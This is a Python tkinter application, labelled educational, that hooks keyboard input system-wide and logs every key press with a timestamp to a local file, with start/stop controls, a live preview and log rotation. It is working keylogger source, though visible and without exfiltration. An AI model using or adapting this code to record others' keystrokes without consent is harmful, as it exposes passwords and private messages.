import tkinter as tk
from tkinter import ttk, messagebox
import keyboard
import datetime
from pathlib import Path
import threading

class KeyloggerApp:
    def __init__(self, root):
        self.root = root
        self.root.title("Keylogger (Educational Use Only)")
        self.root.geometry("500x400")
        self.root.resizable(False, False)
        
        # Configuration
        self.logging = False
        self.LOG_FILE = "keystrokes.log"
        self.MAX_FILE_SIZE = 1024 * 1024  # 1MB
        
        # Create GUI elements
        self.create_widgets()
        
        # Make sure we clean up when window closes
        self.root.protocol("WM_DELETE_WINDOW", self.on_close)
        
    def create_widgets(self):
        # Header
        header = ttk.Label(self.root, 
                         text="Keylogger (For Educational Purposes Only)",
                         font=('Helvetica', 14, 'bold'))
        header.pack(pady=10)
        
        # Warning label
        warning = ttk.Label(self.root, 
                           text="WARNING: Use only with proper consent and for legal purposes",
                           foreground='red')
        warning.pack(pady=5)
        
        # Status frame
        status_frame = ttk.LabelFrame(self.root, text="Status", padding=10)
        status_frame.pack(pady=10, fill='x', padx=10)
        
        self.status_label = ttk.Label(status_frame, text="Not logging", foreground='red')
        self.status_label.pack()
        
        self.log_count_label = ttk.Label(status_frame, text="Keys logged: 0")
        self.log_count_label.pack()
        
        # Log file info
        self.log_file_label = ttk.Label(status_frame, text=f"Log file: {self.LOG_FILE}")
        self.log_file_label.pack()
        
        # Controls frame
        controls_frame = ttk.LabelFrame(self.root, text="Controls", padding=10)
        controls_frame.pack(pady=10, fill='x', padx=10)
        
        self.start_button = ttk.Button(controls_frame, 
                                     text="Start Logging", 
                                     command=self.start_logging)
        self.start_button.pack(side='left', padx=5)
        
        self.stop_button = ttk.Button(controls_frame, 
                                    text="Stop Logging", 
                                    command=self.stop_logging,
                                    state='disabled')
        self.stop_button.pack(side='left', padx=5)
        
        self.view_log_button = ttk.Button(controls_frame,
                                         text="View Log File",
                                         command=self.view_log)
        self.view_log_button.pack(side='right', padx=5)
        
        # Log preview
        log_frame = ttk.LabelFrame(self.root, text="Recent Keystrokes", padding=10)
        log_frame.pack(pady=10, fill='both', expand=True, padx=10)
        
        self.log_text = tk.Text(log_frame, height=10, wrap='word')
        self.log_text.pack(fill='both', expand=True)
        
        scrollbar = ttk.Scrollbar(self.log_text)
        scrollbar.pack(side='right', fill='y')
        self.log_text.config(yscrollcommand=scrollbar.set)
        scrollbar.config(command=self.log_text.yview)
        
        # Initialize key counter
        self.keys_logged = 0
        
    def start_logging(self):
        if not self.logging:
            # Create log file if it doesn't exist
            Path(self.LOG_FILE).touch(exist_ok=True)
            
            # Start keyboard hook in a separate thread
            self.logging = True
            self.keyboard_thread = threading.Thread(target=self.setup_keyboard_hook, daemon=True)
            self.keyboard_thread.start()
            
            # Update UI
            self.status_label.config(text="Logging active", foreground='green')
            self.start_button.config(state='disabled')
            self.stop_button.config(state='normal')
            self.log_text.insert('end', "Logging started...\n")
            
    def stop_logging(self):
        if self.logging:
            self.logging = False
            keyboard.unhook_all()
            
            # Update UI
            self.status_label.config(text="Not logging", foreground='red')
            self.start_button.config(state='normal')
            self.stop_button.config(state='disabled')
            self.log_text.insert('end', "Logging stopped...\n")
            
    def setup_keyboard_hook(self):
        def on_key_press(event):
            try:
                # Get current timestamp
                timestamp = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
                
                # Handle special keys
                key = event.name
                if len(key) > 1:
                    key = f"[{key.upper()}]"
                
                # Write to log file
                with open(self.LOG_FILE, 'a') as f:
                    f.write(f"{timestamp} - {key}\n")
                
                # Update counters
                self.keys_logged += 1
                
                # Update UI in main thread
                self.root.after(0, self.update_ui, key)
                
                # Rotate log file if it gets too large
                if Path(self.LOG_FILE).stat().st_size > self.MAX_FILE_SIZE:
                    self.rotate_log()
                    
            except Exception as e:
                print(f"Error logging key: {e}")
        
        # Set up keyboard hook
        keyboard.on_press(on_key_press)
        
        # Keep the thread alive while logging
        while self.logging:
            keyboard.wait()
    
    def rotate_log(self):
        """Rotate the log file when it gets too large"""
        try:
            timestamp = datetime.datetime.now().strftime('%Y%m%d_%H%M%S')
            backup_file = f"{self.LOG_FILE}.{timestamp}.bak"
            Path(self.LOG_FILE).rename(backup_file)
            self.log_text.insert('end', f"Rotated log file to {backup_file}\n")
        except Exception as e:
            self.log_text.insert('end', f"Error rotating log file: {e}\n")
    
    def update_ui(self, key):
        """Update the UI with new key press"""
        self.log_count_label.config(text=f"Keys logged: {self.keys_logged}")
        
        # Show last few keys in the preview
        self.log_text.insert('end', f"{key} ")
        self.log_text.see('end')
        
        # Limit the preview size
        if float(self.log_text.index('end-1c')) > 100:
            self.log_text.delete(1.0, 2.0)
    
    def view_log(self):
        try:
            with open(self.LOG_FILE, 'r') as f:
                content = f.read()
            
            # Create a new window to view the log
            log_window = tk.Toplevel(self.root)
            log_window.title("Log File Contents")
            log_window.geometry("600x400")
            
            text = tk.Text(log_window, wrap='word')
            text.pack(fill='both', expand=True)
            
            scrollbar = ttk.Scrollbar(text)
            scrollbar.pack(side='right', fill='y')
            text.config(yscrollcommand=scrollbar.set)
            scrollbar.config(command=text.yview)
            
            text.insert('end', content)
            text.config(state='disabled')
            
        except Exception as e:
            messagebox.showerror("Error", f"Could not read log file: {e}")
    
    def on_close(self):
        """Clean up when closing the application"""
        if self.logging:
            self.stop_logging()
        
        if messagebox.askokcancel("Quit", "Do you want to quit the application?"):
            self.root.destroy()

if __name__ == "__main__":
    root = tk.Tk()
    app = KeyloggerApp(root)
    root.mainloop()